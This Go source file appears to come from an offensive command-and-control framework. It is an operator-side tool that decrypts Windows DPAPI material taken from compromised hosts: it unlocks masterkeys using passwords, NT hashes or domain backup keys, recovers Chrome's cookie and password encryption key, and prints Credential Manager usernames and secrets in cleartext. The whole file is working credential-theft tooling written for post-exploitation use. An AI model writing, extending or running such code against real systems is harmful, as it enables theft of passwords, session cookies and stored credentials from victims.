package main

// Controller-local, OFFLINE DPAPI decryptor. This is NOT a peer command: it runs
// entirely on the operator host against artifacts the harvest `dpapi` collector
// exfiltrated (masterkey files, credential files, Local State, raw blobs). No
// mesh traffic, no rascal involvement — the on-target side only LOCATED the
// encrypted bytes; all decryption happens here with pkg/dpapi (pure-Go).
//
// Secrets (password / NT-hash / backup-key) are read from flags and are NEVER
// written to the audit log — only the subcommand and file path are recorded.

import (
	"crypto/rsa"
	"crypto/x509"
	"encoding/binary"
	"encoding/hex"
	"encoding/pem"
	"fmt"
	"os"
	"strings"
	"unicode/utf16"

	"internal/sync-mesh/pkg/audit"
	"internal/sync-mesh/pkg/dpapi"
	"internal/sync-mesh/pkg/tui"
)

// runDPAPI dispatches the offline `dpapi` subcommands. It returns nothing; all
// output goes to stdout (this is a local, interactive tool).
func runDPAPI(args []string) {
	if len(args) == 0 {
		dpapiUsage()
		return
	}
	sub := strings.ToLower(args[0])
	rest := args[1:]
	switch sub {
	case "masterkey", "mk":
		dpapiMasterkey(rest)
	case "blob":
		dpapiBlob(rest)
	case "chrome":
		dpapiChrome(rest)
	case "cred", "credential":
		dpapiCred(rest)
	case "gaps", "restgaps":
		for _, g := range dpapi.RestGaps() {
			fmt.Printf("  %s•%s %s\n", tui.Gray, tui.Reset, g)
		}
	default:
		dpapiUsage()
	}
}

func dpapiUsage() {
	fmt.Printf("  %sOffline DPAPI decryptor%s (local only — operates on exfiltrated artifacts, no mesh traffic)\n", tui.Bold, tui.Reset)
	fmt.Printf("  %sdpapi masterkey <file> --sid <SID> [--password <pw> | --nthash <hex> | --sha1 <hex> | --system <hex> | --pvk <key.pem>]%s\n", tui.Dim, tui.Reset)
	fmt.Printf("  %sdpapi blob <file> --mk <hex64> [--entropy <hex> | --entropy-str <s>]%s\n", tui.Dim, tui.Reset)
	fmt.Printf("  %sdpapi chrome <LocalState> --mk <hex64>            (recovers the os_crypt AES key)%s\n", tui.Dim, tui.Reset)
	fmt.Printf("  %sdpapi cred <file> --mk <hex64> [--entropy <hex>]   (Credential Manager entry)%s\n", tui.Dim, tui.Reset)
	fmt.Printf("  %sdpapi gaps                                         (honest rest-gaps)%s\n", tui.Dim, tui.Reset)
	fmt.Println(tui.Warn("Decrypted output is CLEARTEXT on your local terminal/scrollback. Secrets passed via flags are never logged."))
}

// dpapiFlags is a tiny --key value parser (bare positional args kept in Pos).
type dpapiFlags struct {
	m   map[string]string
	Pos []string
}

func parseDPAPIFlags(args []string) dpapiFlags {
	f := dpapiFlags{m: map[string]string{}}
	for i := 0; i < len(args); i++ {
		a := args[i]
		if strings.HasPrefix(a, "--") {
			key := strings.TrimPrefix(a, "--")
			if eq := strings.IndexByte(key, '='); eq >= 0 {
				f.m[strings.ToLower(key[:eq])] = key[eq+1:]
				continue
			}
			if i+1 < len(args) && !strings.HasPrefix(args[i+1], "--") {
				f.m[strings.ToLower(key)] = args[i+1]
				i++
			} else {
				f.m[strings.ToLower(key)] = "true"
			}
			continue
		}
		f.Pos = append(f.Pos, a)
	}
	return f
}

func (f dpapiFlags) get(k string) string { return f.m[k] }

// auditDPAPI records the action WITHOUT any secret material.
func auditDPAPI(sub, file string) {
	if auditLog != nil {
		auditLog.Log(audit.EventExternalTool, "", "dpapi "+sub, "file="+file)
	}
}

func dpapiMasterkey(args []string) {
	f := parseDPAPIFlags(args)
	if len(f.Pos) < 1 {
		fmt.Println(tui.Err("usage: dpapi masterkey <file> --sid <SID> --password|--nthash|--sha1|--system|--pvk ..."))
		return
	}
	path := f.Pos[0]
	raw, err := os.ReadFile(path)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	mkf, err := dpapi.ParseMasterKeyFile(raw)
	if err != nil {
		fmt.Println(tui.Err("parse masterkey: " + err.Error()))
		return
	}
	auditDPAPI("masterkey", path)
	fmt.Printf("  %sGUID:%s %s   %sdomain-key:%s %v\n", tui.Dim, tui.Reset, mkf.Guid, tui.Dim, tui.Reset, mkf.HasDomainKey())

	sid := f.get("sid")
	var key []byte
	switch {
	case f.get("password") != "":
		key, err = mkf.UnlockWithPassword(sid, f.get("password"))
	case f.get("nthash") != "":
		key, err = unlockHex(mkf.UnlockWithNTHash, sid, f.get("nthash"))
	case f.get("sha1") != "":
		key, err = unlockHex(mkf.UnlockWithSHA1, sid, f.get("sha1"))
	case f.get("system") != "":
		var half []byte
		if half, err = hex.DecodeString(f.get("system")); err == nil {
			key, err = mkf.UnlockWithSystemKey(half)
		}
	case f.get("pvk") != "":
		priv, perr := loadRSAKey(f.get("pvk"))
		if perr != nil {
			fmt.Println(tui.Err("load backup key: " + perr.Error()))
			return
		}
		key, err = mkf.UnlockWithDomainKey(priv)
	default:
		fmt.Println(tui.Err("no secret given (need one of --password/--nthash/--sha1/--system/--pvk)"))
		return
	}
	if err != nil {
		fmt.Println(tui.Err("unlock: " + err.Error()))
		return
	}
	fmt.Println(tui.Ok("masterkey recovered"))
	fmt.Printf("  %smk (hex):%s %s\n", tui.Dim, tui.Reset, hex.EncodeToString(key))
	fmt.Println(tui.Warn("This 64-byte key decrypts every DPAPI blob in that context — cleartext, local only."))
}

// unlockHex adapts the (sid, []byte) unlock methods to a hex-string flag.
func unlockHex(fn func(string, []byte) ([]byte, error), sid, hexVal string) ([]byte, error) {
	b, err := hex.DecodeString(hexVal)
	if err != nil {
		return nil, err
	}
	return fn(sid, b)
}

func dpapiBlob(args []string) {
	f := parseDPAPIFlags(args)
	if len(f.Pos) < 1 || f.get("mk") == "" {
		fmt.Println(tui.Err("usage: dpapi blob <file> --mk <hex64> [--entropy <hex> | --entropy-str <s>]"))
		return
	}
	raw, err := os.ReadFile(f.Pos[0])
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	mk, err := hex.DecodeString(f.get("mk"))
	if err != nil {
		fmt.Println(tui.Err("--mk must be hex: " + err.Error()))
		return
	}
	entropy := entropyFlag(f)
	bl, err := dpapi.ParseBlob(raw)
	if err != nil {
		fmt.Println(tui.Err("parse blob: " + err.Error()))
		return
	}
	auditDPAPI("blob", f.Pos[0])
	clear, err := bl.Decrypt(mk, entropy)
	if err == dpapi.ErrBlobSignature {
		fmt.Println(tui.Warn("decrypted, but the integrity signature did NOT verify (wrong masterkey/entropy?) — showing anyway:"))
	} else if err != nil {
		fmt.Println(tui.Err("decrypt: " + err.Error()))
		return
	} else {
		fmt.Println(tui.Ok("blob decrypted + signature verified"))
	}
	printSecretBytes(clear)
}

func dpapiChrome(args []string) {
	f := parseDPAPIFlags(args)
	if len(f.Pos) < 1 || f.get("mk") == "" {
		fmt.Println(tui.Err("usage: dpapi chrome <LocalState> --mk <hex64>"))
		return
	}
	raw, err := os.ReadFile(f.Pos[0])
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	mk, err := hex.DecodeString(f.get("mk"))
	if err != nil {
		fmt.Println(tui.Err("--mk must be hex: " + err.Error()))
		return
	}
	keyBlobBytes, err := dpapi.ChromeEncryptedKeyBlob(raw)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	bl, err := dpapi.ParseBlob(keyBlobBytes)
	if err != nil {
		fmt.Println(tui.Err("parse os_crypt key blob: " + err.Error()))
		return
	}
	auditDPAPI("chrome", f.Pos[0])
	aesKey, err := bl.Decrypt(mk, nil)
	if err != nil && err != dpapi.ErrBlobSignature {
		fmt.Println(tui.Err("decrypt os_crypt key: " + err.Error()))
		return
	}
	fmt.Println(tui.Ok("Chromium os_crypt key recovered"))
	fmt.Printf("  %saes key (hex):%s %s\n", tui.Dim, tui.Reset, hex.EncodeToString(aesKey))
	fmt.Printf("  %sUse this key to AES-256-GCM-decrypt v10/v11 values from Login Data / Cookies offline.%s\n", tui.Gray, tui.Reset)
}

func dpapiCred(args []string) {
	f := parseDPAPIFlags(args)
	if len(f.Pos) < 1 || f.get("mk") == "" {
		fmt.Println(tui.Err("usage: dpapi cred <file> --mk <hex64> [--entropy <hex>]"))
		return
	}
	raw, err := os.ReadFile(f.Pos[0])
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	mk, err := hex.DecodeString(f.get("mk"))
	if err != nil {
		fmt.Println(tui.Err("--mk must be hex: " + err.Error()))
		return
	}
	blobBytes, err := dpapi.CredentialFileBlob(raw)
	if err != nil {
		fmt.Println(tui.Err(err.Error()))
		return
	}
	bl, err := dpapi.ParseBlob(blobBytes)
	if err != nil {
		fmt.Println(tui.Err("parse credential blob: " + err.Error()))
		return
	}
	clear, err := bl.Decrypt(mk, entropyFlag(f))
	if err != nil && err != dpapi.ErrBlobSignature {
		fmt.Println(tui.Err("decrypt: " + err.Error()))
		return
	}
	cred, err := dpapi.ParseCredentialBlob(clear)
	if err != nil {
		fmt.Println(tui.Err("parse CREDENTIAL: " + err.Error()))
		return
	}
	auditDPAPI("cred", f.Pos[0])
	fmt.Println(tui.Ok("credential decrypted"))
	fmt.Printf("  %starget:%s   %s\n", tui.Dim, tui.Reset, cred.Target)
	fmt.Printf("  %susername:%s %s\n", tui.Dim, tui.Reset, cred.Username)
	if cred.Comment != "" {
		fmt.Printf("  %scomment:%s  %s\n", tui.Dim, tui.Reset, cred.Comment)
	}
	fmt.Printf("  %ssecret:%s   %s\n", tui.Dim, tui.Reset, cred.SecretString())
}

// entropyFlag reads --entropy (hex) or --entropy-str (raw string).
func entropyFlag(f dpapiFlags) []byte {
	if s := f.get("entropy-str"); s != "" {
		return []byte(s)
	}
	if h := f.get("entropy"); h != "" {
		if b, err := hex.DecodeString(h); err == nil {
			return b
		}
	}
	return nil
}

// printSecretBytes shows decrypted bytes as UTF-8/UTF-16 text when printable,
// else as hex, on the local terminal.
func printSecretBytes(b []byte) {
	if s := asPrintable(b); s != "" {
		fmt.Printf("  %svalue:%s %s\n", tui.Dim, tui.Reset, s)
		return
	}
	fmt.Printf("  %svalue (hex):%s %s\n", tui.Dim, tui.Reset, hex.EncodeToString(b))
}

// asPrintable returns b as text if it is mostly printable (UTF-16LE or ASCII),
// else "".
func asPrintable(b []byte) string {
	if len(b) >= 2 && b[1] == 0x00 { // heuristic: UTF-16LE
		s := utf16Text(b)
		if s != "" {
			return s
		}
	}
	printable := 0
	for _, c := range b {
		if c == 0x09 || c == 0x0a || c == 0x0d || (c >= 0x20 && c < 0x7f) {
			printable++
		}
	}
	if len(b) > 0 && printable*100/len(b) >= 90 {
		return string(b)
	}
	return ""
}

func loadRSAKey(path string) (*rsa.PrivateKey, error) {
	pemBytes, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	block, _ := pem.Decode(pemBytes)
	if block == nil {
		return nil, fmt.Errorf("no PEM block in %s (expected an RSA private key)", path)
	}
	if k, err := x509.ParsePKCS1PrivateKey(block.Bytes); err == nil {
		return k, nil
	}
	k, err := x509.ParsePKCS8PrivateKey(block.Bytes)
	if err != nil {
		return nil, err
	}
	rk, ok := k.(*rsa.PrivateKey)
	if !ok {
		return nil, fmt.Errorf("PEM key is not RSA")
	}
	return rk, nil
}

// utf16Text decodes UTF-16LE bytes to a string, stopping at a NUL; returns ""
// if the result contains non-printable runes.
func utf16Text(b []byte) string {
	u := make([]uint16, 0, len(b)/2)
	for i := 0; i+1 < len(b); i += 2 {
		c := binary.LittleEndian.Uint16(b[i:])
		if c == 0 {
			break
		}
		u = append(u, c)
	}
	s := string(utf16.Decode(u))
	for _, r := range s {
		if r != '\t' && r != '\n' && r != '\r' && (r < 0x20 || r == 0xfffd) {
			return ""
		}
	}
	return s
}
